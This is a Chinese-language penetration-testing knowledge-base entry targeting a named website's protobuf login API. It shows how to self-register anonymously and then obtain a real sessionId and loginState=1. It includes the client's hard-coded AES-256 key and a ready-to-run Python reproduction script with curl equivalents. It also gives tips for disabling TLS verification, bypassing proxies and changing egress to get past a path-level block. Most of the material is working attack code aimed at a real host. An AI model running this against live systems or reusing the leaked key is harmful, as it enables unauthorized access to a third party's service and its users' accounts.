# s123321.com /c/l 登录 → 直发 sessionId + loginState=1（自建账号即可）

## 0. 结论

`/c/l`（客户端 Login 命令）在本产品上是**普通业务命令**，准入只看「protobuf 能否正确解码」，
没有签名、时间戳、设备绑定、验证码。配合 `/c/u` 零凭据自助建号（KB 666），
攻击者可以：

```
匿名 → POST /c/u 建号 → POST /c/l 用刚建的口令登录 → 拿到 f4=sessionId(GUID) + f8=loginState=1
```

全程无 Cookie、无 Authorization、无短信/邮箱验证、无管理凭据。

关键判据是**阴性对照**：同一账号换错口令只回 41B「账号不存在或者密码错误」f8=2、无任何会话字段；
命中正确口令才出现 f3/f4/f5/f15/f35 与 f8=1 —— 证明是真实认证结果，不是固定回显。

同族协议与双信封细节见 KB 622；建号写面见 KB 666。本条只讲**登录成功面**。

## 1. 前置条件

1. 一个已建好的账号 + 口令（按 KB 666：`POST /c/u`，零凭据，手机号非必填）。
2. 直连目标 443：`requests` 用 `trust_env=False` / `verify=False`；`curl` 用 `--noproxy '*'`；
   本机 DNS 被 TUN 劫持成 198.18.x 时用 `--resolve <host>:443:<真实A>`。
3. `+plain` 信封不需要密钥。仅当要打 `+ab` 时才需要客户端硬编码 32B 密钥（见 §2.3）。
4. 发包间隔 ≥3s、并发 1，便于逐发判读。
   ⚠️ **不要沿用旧条目里「4 发/10 分钟/IP 频控」的说法** —— KB 665 已证否：同 IP 连投 19 发全 200；
   真正的 403 是路径级/地区策略（`GET /` 200 而 `/c/*` 403，43B JSON）。

## 2. 请求真值

### 2.1 `/c/l` +plain —— 裸 protobuf 请求

```
POST /c/l HTTP/1.1
Host: <HOST>
Content-Type: application/x-protobuf+plain
Accept: application/x-protobuf+plain
Content-Length: <n>
```

body 字段（顺序无关，均为 wire type 2 除注明外）：

| field | 类型 | 实测值 / 含义 |
|---|---|---|
| 1 | string | 用户账号（必填） |
| 2 | string | 登录口令（必填） |
| 6 | varint | `5` —— 客户端类型/渠道（照抄） |
| 7 | string | `bmw080923` —— 产品/线路标识（照抄） |
| 8 | string | `2.18.0` —— 客户端版本（照抄） |
| 9 | varint | `1`（照抄） |

编码示例（用 §4 的 `f_str` / `f_varint` 拼，不要手拼 hex）：

```python
body = f_str(1, account) + f_str(2, password) + f_varint(6, 5) \
     + f_str(7, "bmw080923") + f_str(8, "2.18.0") + f_varint(9, 1)
```

### 2.2 成功响应（≈2817B）

| field | 实测值 | 含义 |
|---|---|---|
| 1 | varint `40000` | **通用业务码，成功时也是 40000，不要拿它当判据** |
| 2 | `"没有可用的彩种"` | 与登录结果无关的业务提示 |
| 3 | 账号回显 | 账号 |
| 4 | `"49a3d714-4571-4caf-88bb-953d722860fc"` | **sessionId (GUID)** ← 核心 |
| 5 | 用户名 | userName |
| 6 | `642451845360000000` | 时间类大整数（语义未定） |
| 7 | varint `3` | memberType = 普通会员 |
| 8 | varint `1` | **loginState = 1 已登录** |
| 15 | 2377B 中文运营公告 | 登录后下发的公告 |
| 35 | base64 blob | 未解析 |

### 2.3 `/c/l` +ab —— 同 body 加密

```
body = AES-256-ECB-PKCS7( BZip2(level=5, 上面同一段明文 protobuf) )
key  = UTF8("pqQ4zEafHEGIQLXom8ZhCsZxbXjZU0ge")   # 32B，客户端 IL 硬编码常量
Content-Type / Accept: application/x-protobuf+ab
```

实测：200，2817B；离线 `AES-256-ECB 解密 → unpad → BZip2 解压` 得与 §2.2 同语义内容，
但 **f4 是另一个新 GUID**（每次登录独立签发）。说明两条信封走同一认证逻辑，复现不依赖客户端形态。

### 2.4 阴性对照（必做）

同账号、口令改成任意错误值：

- 响应 `200 / 41B`
- `f1=40000`、`f2="账号不存在或者密码错误"`、`f8=2`
- **无** f3 / f4 / f5 / f15 / f35

对照成立才能断言：f4/f8=1 是口令正确时服务端真实签发的会话，而非固定回包。

## 3. 判据（三条全中才算成立）

1. `/c/la` 空体 → 200 / 4B `08a09c01`（通道开）。
2. `/c/l` 正确口令 → 200，报文≈2.8KB，**同时**出现 f4（GUID 形态字符串）、f5、f7=3、f8=1。
3. 同账号错口令 → 200 / **41B**，f8=2、无 f4/f5。

只看 f1 一定误判：成功与失败都是 40000。报文长度 + f8 + f4 三者一起看。

## 4. 复现脚本（plain 主路径 + 阴性对照）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""s123321.com /c/l 登录取得登录态（plain 信封）+ 阴性对照
用法: python s123321_c_l_login.py <HOST> <账号> <口令>
说明: 账号先用 KB 666 的 /c/u 无凭据建好；本脚本只发 3 发（gate / login / wrong-pwd）。
"""
import sys, ssl, time, binascii, hashlib, http.client

def varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | 0x80]) if n else bytes([b])
        if not n:
            return out

def f_str(field, s):
    b = s.encode() if isinstance(s, str) else s
    return varint(field << 3 | 2) + varint(len(b)) + b

def f_varint(field, n):
    return varint(field << 3 | 0) + varint(n)

def login_body(account, password):
    return (f_str(1, account) + f_str(2, password) + f_varint(6, 5) +
            f_str(7, "bmw080923") + f_str(8, "2.18.0") + f_varint(9, 1))

def post(host, path, body):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    # DNS 被 TUN 劫持时：host 传真实 A，补 header Host: <域名>
    conn = http.client.HTTPSConnection(host, 443, timeout=25, context=ctx)
    conn.request("POST", path, body=body, headers={
        "Content-Type": "application/x-protobuf+plain",
        "Accept":       "application/x-protobuf+plain",
        "User-Agent":   ("Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 "
                         "(KHTML, like Gecko) Chrome/62.0.3202.9 Safari/537.36"),
    })
    r = conn.getresponse()
    data = r.read()
    conn.close()
    return r.status, data

def rd_varint(buf, i):
    n = s = 0
    while True:
        b = buf[i]; i += 1
        n |= (b & 0x7F) << s; s += 7
        if not b & 0x80:
            return n, i

def dump(buf):
    i, out = 0, []
    while i < len(buf):
        tag, i = rd_varint(buf, i)
        f, wt = tag >> 3, tag & 7
        if wt == 0:
            v, i = rd_varint(buf, i); out.append("f%d=%d" % (f, v))
        elif wt == 2:
            ln, i = rd_varint(buf, i); v = buf[i:i+ln]; i += ln
            if len(v) > 120:
                out.append("f%d=<%dB>" % (f, len(v)))
            else:
                try:    out.append("f%d=%r" % (f, v.decode()))
                except UnicodeDecodeError: out.append("f%d=%s" % (f, binascii.hexlify(v).decode()))
        else:
            break
    return out

def show(tag, st, d):
    print("%s %s %dB sha1=%s" % (tag, st, len(d), hashlib.sha1(d).hexdigest()[:8]))
    for x in dump(d):
        print("   ", x)

def main():
    host = sys.argv[1]; acct = sys.argv[2]; pw = sys.argv[3]
    st, d = post(host, "/c/la", b"");                 show("[1] /c/la ", st, d)
    time.sleep(3)
    st, d = post(host, "/c/l", login_body(acct, pw)); show("[2] /c/l  ", st, d)
    time.sleep(3)
    st, d = post(host, "/c/l", login_body(acct, pw + "_WRONG")); show("[3] wrongpwd", st, d)

if __name__ == "__main__":
    main()
```

`+ab` 版本只需替换信封（同 KB 622 的 `ab_enc/ab_dec`）：

```python
import bz2
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
K1 = b"pqQ4zEafHEGIQLXom8ZhCsZxbXjZU0ge"
ab_enc = lambda p: AES.new(K1, AES.MODE_ECB).encrypt(pad(bz2.compress(p, 5), 16))
ab_dec = lambda c: bz2.decompress(unpad(AES.new(K1, AES.MODE_ECB).decrypt(c), 16))
# header 改为 application/x-protobuf+ab；响应先 ab_dec 再 dump
```

curl 等价（body 先落盘 body.bin）：

```bash
curl.exe -sk --noproxy '*' --http1.1 \
  -H 'Content-Type: application/x-protobuf+plain' \
  -H 'Accept: application/x-protobuf+plain' \
  --data-binary @body.bin \
  "https://<HOST>/c/l" -o resp.bin -w '%{http_code} %{size_download}\n'
xxd -p resp.bin
```

## 5. 失败原因对照

| 现象 | 根因 / 处理 |
|---|---|
| 200 / 41B，f2「账号不存在或者密码错误」，f8=2 | 口令错或账号没建成。先用 KB 666 的 `/c/u` 建号并做幂等复核；确认 field7=口令、field11=账号 |
| 200 / 2.8KB 但 f8 不是 1 | 拿到的不是登录响应（可能是别的命令/缓存/网关页），核对 path 与 Content-Type |
| 403，43B JSON，`GET /` 却 200 | 路径级/地区策略，不是频控（KB 665 已证否 4 发/10 分钟说）。换全新出口单发定性，先打 1 发 `/c/la` |
| 200 返回 HTML / 封禁页 | 走了本机代理 / TUN / CDN 拦截页。`--noproxy '*'`、`trust_env=False`、必要时 `--resolve` |
| 415 / 被当 JSON 解析 | `Content-Type` 与 `Accept` 必须都是 `application/x-protobuf+plain` |
| 回 field1=40000 就以为失败 | 误判。成功也是 40000，看 f8/f4/报文长度 |
| `+ab` 解密 padding/CRC 错 | 顺序反了（加密先 BZip2 再 AES；解密先 AES 再 BZip2）；key 是 32B UTF-8 字符串不是 hex |
| TLS/SNI 错 | 用真实域名 Host/SNI，不要直接用 IP |

## 6. 边界（诚实结论）

- 已证：零凭据建号 → 该账号可登录 → 服务端真实签发 sessionId 与 loginState=1；两信封同语义；
  阴性对照证明认证结果真实。
- 已证**未**打开数据面：带 `Authorization: Bearer <sessionId>` 回投 `/c/la`、`/c/we`、`/c/ce`、`/c/s`，
  响应与匿名基线逐字节相同（`/c/s` 仍 403「无权限访问」）。会话身份是自建普通会员（memberType=3）。
- 未证：后台权限、业务数据越权、该 GUID 在其它子系统（H5/充值/客服）是否被认可。
  拿到 sessionId 后应在各业务域名逐个回投验证，不要从本条外推「已进后台」。
- 测试账号在目标侧会长期存在，验证完成后按需清理/记录。